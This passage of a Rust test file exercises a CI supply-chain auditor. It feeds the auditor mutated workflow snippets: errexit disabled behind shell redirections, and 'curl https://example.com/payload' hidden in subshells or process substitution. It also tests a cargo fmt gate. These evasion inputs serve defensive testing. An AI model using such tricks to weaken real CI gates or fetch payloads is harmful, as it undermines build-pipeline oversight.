            "Round 11 benign `{tag}` must pass: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn round12_case_redirection_prefix_and_subshell_distinction_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_r12_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&tmp_base);

    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let supply_block = format!("          {supply_line}\n");
    assert!(ci_original.contains(&supply_block));

    // NEG 1-11: 댓글 7991984542 Blocking 1의 4변형(`>/dev/null`, `2>/dev/null`, `</dev/null`,
    // `> >(cat)`)과 함께 공백 분리 리다이렉션(`> /dev/null`), FD 복제(`2>&1`), `&>/dev/null`,
    // 대입+리다이렉션 혼합, 인자 사이 리다이렉션(`set >/dev/null +e`), 일반 줄 선행 리다이렉션,
    // 프로세스 치환 내부 은닉을 전수 거부해야 한다.
    let errexit_neg_cases: [(&str, &str); 11] = [
        (
            "case_paren_redir_stdout",
            "case x in\n          (x) >/dev/null set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_stderr",
            "case x in\n          (x) 2>/dev/null set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_stdin",
            "case x in\n          (x) </dev/null set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_proc_subst",
            "case x in\n          (x) > >(cat) set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_spaced_target",
            "case x in\n          (x) > /dev/null 2> /dev/null set +o errexit -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_dup_fd",
            "case x in\n          (x) 2>&1 set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_amp_gt",
            "case x in\n          (x) &>/dev/null set +e -- \")\" ;;\n          esac",
        ),
        (
            "case_paren_redir_env_and_mid_arg",
            "case x in\n          (x) >/dev/null FOO=1 builtin >/dev/null set 2>/dev/null +e -- \")\" ;;\n          esac",
        ),
        (
            "case_noparen_redir_stdout",
            "case x in\n          x) >/dev/null set +e -- \")\" ;;\n          esac",
        ),
        ("plain_leading_redir_dup_fd", "2>&1 set +e"),
        ("plain_mid_arg_redir_set", "set >/dev/null +e"),
    ];
    for (i, (tag, disable)) in errexit_neg_cases.iter().enumerate() {
        let p = tmp_base.join(format!("r12_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {disable}\n          {supply_line}\n          true\n"),
            1,
        );
        assert_ne!(mutated, ci_original, "Round 12 NEG `{tag}` did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("errexit")),
            "Round 12 `{tag}` must be rejected naming errexit: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 12 `{tag}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // NEG 12-14: 서브셸 후행 리다이렉션(`(subshell) >/dev/null`, `(subshell) > >(cat)`)을
    // `(pat)` 접두로 오인해 서브셸 내부 명령(`curl`)을 소거하면 안 되며, 프로세스 치환 내부의
    // 금지 명령(`> >(curl ...)`)도 소거되면 안 된다.
    let subshell_neg_cases: [(&str, &str); 3] = [
        (
            "case_subshell_trailing_redir_curl",
            "case x in\n          x)\n            (curl https://example.com/payload) >/dev/null\n            ;;\n          esac",
        ),
        (
            "case_subshell_trailing_proc_subst_curl",
            "case x in\n          x)\n            (curl https://example.com/payload) > >(cat)\n            ;;\n          esac",
        ),
        (
            "case_redir_proc_subst_hidden_curl",
            "case x in\n          (x) > >(curl https://example.com/payload) : -- \")\" ;;\n          esac",
        ),
    ];
    for (i, (tag, snippet)) in subshell_neg_cases.iter().enumerate() {
        let p = tmp_base.join(format!("r12_sub_neg_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {snippet}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(
            mutated, ci_original,
            "Round 12 subshell NEG `{tag}` did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("network download via `curl`")),
            "Round 12 `{tag}` must not strip subshell/proc-subst `curl`: {errs:#?}"
        );
        assert!(
            errs.iter()
                .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 12 `{tag}` must also invalidate gate reachability: {errs:#?}"
        );
    }

    // POS 1-6: 무해 명령(`:`/`echo`)에 대한 리다이렉션 선행 `case` 본문 4변형 및
    // `case` 내부 무해 서브셸 후행 리다이렉션(`(echo ok) >/dev/null`, `(echo ok) > >(cat) 2>&1`)은 통과해야 한다.
    let pos_cases: [(&str, &str); 6] = [
        (
            "benign_case_redir_stdout",
            "case x in\n          (x) >/dev/null : -- \")\" ;;\n          esac",
        ),
        (
            "benign_case_redir_stderr",
            "case x in\n          (x) 2>/dev/null : -- \")\" ;;\n          esac",
        ),
        (
            "benign_case_redir_stdin",
            "case x in\n          (x) </dev/null : -- \")\" ;;\n          esac",
        ),
        (
            "benign_case_redir_proc_subst",
            "case x in\n          (x) > >(cat) : -- \")\" ;;\n          esac",
        ),
        (
            "benign_case_subshell_trailing_redir",
            "case x in\n          x)\n            (echo ok) >/dev/null\n            (echo ok) > >(cat) 2>&1\n            ;;\n          esac",
        ),
        (
            "benign_set_minus_e_with_redir",
            "2>&1 set -e >/dev/null",
        ),
    ];
    for (i, (tag, prefix)) in pos_cases.iter().enumerate() {
        let p = tmp_base.join(format!("r12_pos_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(
            &supply_block,
            &format!("          {prefix}\n          {supply_line}\n"),
            1,
        );
        assert_ne!(mutated, ci_original, "Round 12 POS `{tag}` did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.is_empty(),
            "Round 12 benign `{tag}` must pass: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

fn shell_errexit_delta(line: &str) -> Option<bool> {
    let tokens: Vec<&str> = line.split_whitespace().collect();
    if tokens.first().copied() != Some("set") {
        return None;
    }
    let mut delta = None;
    let mut i = 1;
    while i < tokens.len() {
        let tok = tokens[i];
        if tok == "-o" || tok == "+o" {
            if tokens.get(i + 1).copied() == Some("errexit") {
                delta = Some(tok == "-o");
                i += 2;
                continue;
            }
            i += 2;
            continue;
        }
        if let Some(flags) = tok.strip_prefix('-') {
            if flags.contains('e') {
                delta = Some(true);
            }
        } else if let Some(flags) = tok.strip_prefix('+') {
            if flags.contains('e') {
                delta = Some(false);
            }
        }
        i += 1;
    }
    delta
}

fn audit_fmt_gate(root: &Path) -> Vec<String> {
    const GATE_LINE: &str = "cargo fmt --all -- --check";
    let mut errs = Vec::new();
    let path = root.join("scripts/check.sh");
    let script = match fs::read_to_string(&path) {
        Ok(s) => s,
        Err(e) => {
            errs.push(format!("scripts/check.sh unreadable: {e}"));
            return errs;
        }
    };
    let mut errexit_armed = false;
    let mut build_or_test_seen = false;
    let mut gate_line_no: Option<usize> = None;
    for (idx, raw) in script.lines().enumerate() {
        let line_no = idx + 1;
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(delta) = shell_errexit_delta(line) {
            errexit_armed = delta;
        }
        if line == GATE_LINE {
            if gate_line_no.is_none() {
                gate_line_no = Some(line_no);
                if !errexit_armed {
                    errs.push(format!(
                        "scripts/check.sh:{line_no} `{GATE_LINE}` has no active errexit (`set -e`/`set -euo pipefail`)"
                    ));
                }
                if build_or_test_seen {
                    errs.push(format!(
                        "scripts/check.sh:{line_no} `{GATE_LINE}` must run before cargo build/test so a fmt diff fails fast"
                    ));
                }
            }
        } else if line.contains("cargo fmt") {
            errs.push(format!(
                "scripts/check.sh:{line_no} `cargo fmt` must appear only as the standalone unweakened gate `{GATE_LINE}` (found `{line}`)"
            ));
        }
        if line.starts_with("cargo build") || line.starts_with("cargo test") {
            build_or_test_seen = true;
        }
    }
    if gate_line_no.is_none() {
        errs.push(format!(
            "scripts/check.sh must contain a standalone `{GATE_LINE}` gate line"
        ));
    }
    errs
}

fn audit_blame_ignore_revs(root: &Path) -> Vec<String> {
    let mut errs = Vec::new();
    let path = root.join(".git-blame-ignore-revs");
    let text = match fs::read_to_string(&path) {
        Ok(t) => t,
        Err(e) => {
            errs.push(format!(".git-blame-ignore-revs unreadable: {e}"));
            return errs;
        }
    };
    let mut entries = 0usize;
    for (idx, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        entries += 1;
        let valid = line.len() == 40
            && line
                .bytes()
                .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b));
        if !valid {
            errs.push(format!(
                ".git-blame-ignore-revs:{} invalid revision `{line}` (must be a 40-char lowercase hex commit SHA)",
                idx + 1
            ));
        }
    }
    if entries == 0 {
        errs.push(
            ".git-blame-ignore-revs must list at least one pure-format commit SHA".to_string(),
        );
    }
    errs
}

#[test]
fn round13_fmt_gate_and_blame_ignore_revs_controls() {
    // validNB-1 (gemini 2/2, issuecomment-8304780202): `scripts/check.sh`의
    // `cargo fmt --all -- --check` 게이트 삭제·`|| true` 약화(M5)와
    // `.git-blame-ignore-revs` 40-hex 문법 오류(M6)를 시험이 회귀로 고정한다.
    let real_root = workspace_root();

    // POS: 실제 워크스페이스는 두 불변식을 모두 만족해야 한다.
    let errs = audit_fmt_gate(&real_root);
    assert!(
        errs.is_empty(),
        "workspace scripts/check.sh must enforce the standalone fmt gate: {errs:#?}"
    );
    let errs = audit_blame_ignore_revs(&real_root);
    assert!(
        errs.is_empty(),
        "workspace .git-blame-ignore-revs must contain only 40-hex commit SHAs: {errs:#?}"
    );

    const GATE_LINE: &str = "cargo fmt --all -- --check";
    let check_sh_orig = fs::read_to_string(real_root.join("scripts/check.sh")).unwrap();
    let revs_orig = fs::read_to_string(real_root.join(".git-blame-ignore-revs")).unwrap();
    assert!(
        check_sh_orig.lines().any(|l| l.trim() == GATE_LINE),
        "fixture precondition: real scripts/check.sh must carry the gate line"
    );

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_r13_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let write_case = |name: &str, script: &str, revs: Option<&str>| -> PathBuf {
        let p = tmp_base.join(name);
        fs::create_dir_all(p.join("scripts")).unwrap();
        fs::write(p.join("scripts/check.sh"), script).unwrap();
        if let Some(r) = revs {
            fs::write(p.join(".git-blame-ignore-revs"), r).unwrap();
        }
        p
    };

    // POS 1: 주석·빈 줄 추가는 게이트 판정에 영향이 없어야 한다.
    let pos_script = format!("# fmt gate round13\n\n{check_sh_orig}\n# trailing comment\n");
    let pos_revs = format!("\n# added comment\n{revs_orig}");
    let p = write_case("r13_pos_comments", &pos_script, Some(&pos_revs));
    let pos_errs = audit_fmt_gate(&p);
    assert!(
        pos_errs.is_empty(),
        "comments/blank lines around the gate must pass: {pos_errs:#?}"
    );
    let pos_errs = audit_blame_ignore_revs(&p);
    assert!(
        pos_errs.is_empty(),
        "comments/blank lines in .git-blame-ignore-revs must pass: {pos_errs:#?}"
    );

    // NEG M5 변형: 게이트 삭제·약화(`|| true`, `|| :`, `!`, 주석화, 빌드/시험 뒤 이동, errexit 해제).
    let moved_after_test = check_sh_orig
        .replacen(&format!("{GATE_LINE}\n"), "", 1)
        .replacen(
            "cargo test --locked --workspace",
            &format!("cargo test --locked --workspace\n{GATE_LINE}"),
            1,
        );
    let neg_scripts: [(&str, String, &str); 8] = [
        (
            "gate_deleted",
            check_sh_orig.replacen(GATE_LINE, "", 1),
            "must contain a standalone",
        ),
        (
            "gate_or_true",
            check_sh_orig.replacen(GATE_LINE, "cargo fmt --all -- --check || true", 1),
            "unweakened",
        ),
        (
            "gate_or_colon",
            check_sh_orig.replacen(GATE_LINE, "cargo fmt --all -- --check || :", 1),
            "unweakened",
        ),
        (
            "gate_negated",
            check_sh_orig.replacen(GATE_LINE, "! cargo fmt --all -- --check", 1),
            "unweakened",
        ),
        (
            "gate_commented",
            check_sh_orig.replacen(GATE_LINE, "# cargo fmt --all -- --check", 1),
            "must contain a standalone",
        ),
        (
            "gate_moved_after_test",
            moved_after_test,
            "must run before cargo build/test",
        ),
        (
            "errexit_removed",
            check_sh_orig.replacen("set -euo pipefail", "set -u", 1),
            "no active errexit",
        ),
        (
            "errexit_disarmed",
            check_sh_orig.replacen(GATE_LINE, "set +e\ncargo fmt --all -- --check", 1),
            "no active errexit",
        ),
    ];
    for (tag, script, needle) in neg_scripts {
        let p = write_case(&format!("r13_neg_{tag}"), &script, Some(&revs_orig));
        let errs = audit_fmt_gate(&p);
        assert!(
            errs.iter().any(|e| e.contains(needle)),
            "Round 13 NEG `{tag}` must be rejected naming `{needle}`: {errs:#?}"
        );
    }

    // NEG M6 변형: `.git-blame-ignore-revs` 누락·비 40-hex·대문자·꼬리 주석·빈 목록.
    let neg_revs: [(&str, Option<String>, &str); 6] = [
        ("revs_missing", None, "unreadable"),
        (
            "revs_short_sha",
            Some(revs_orig.replacen("bd9c80dcc4b8022f00f7103b95a204de068d49f1", "bd9c80dc", 1)),
            "40-char lowercase hex",
        ),
        (
            "revs_non_hex_char",
            Some(format!("{revs_orig}\n{}\n", "g".repeat(40))),
            "40-char lowercase hex",
        ),
        (
            "revs_uppercase_sha",
            Some(revs_orig.replacen(
                "bd9c80dcc4b8022f00f7103b95a204de068d49f1",
                "BD9C80DCC4B8022F00F7103B95A204DE068D49F1",
                1,
            )),
            "40-char lowercase hex",
        ),
        (
            "revs_trailing_comment",
            Some(format!(
                "{revs_orig}bd9c80dcc4b8022f00f7103b95a204de068d49f1 # pure fmt\n"
            )),
            "40-char lowercase hex",
        ),
        (
            "revs_no_entries",
            Some("# only comments\n\n".to_string()),
            "at least one pure-format commit SHA",
        ),
    ];
    for (tag, revs, needle) in neg_revs {
        let p = write_case(&format!("r13_neg_{tag}"), &check_sh_orig, revs.as_deref());
        let errs = audit_blame_ignore_revs(&p);
        assert!(
            errs.iter().any(|e| e.contains(needle)),
            "Round 13 NEG `{tag}` must be rejected naming `{needle}`: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}
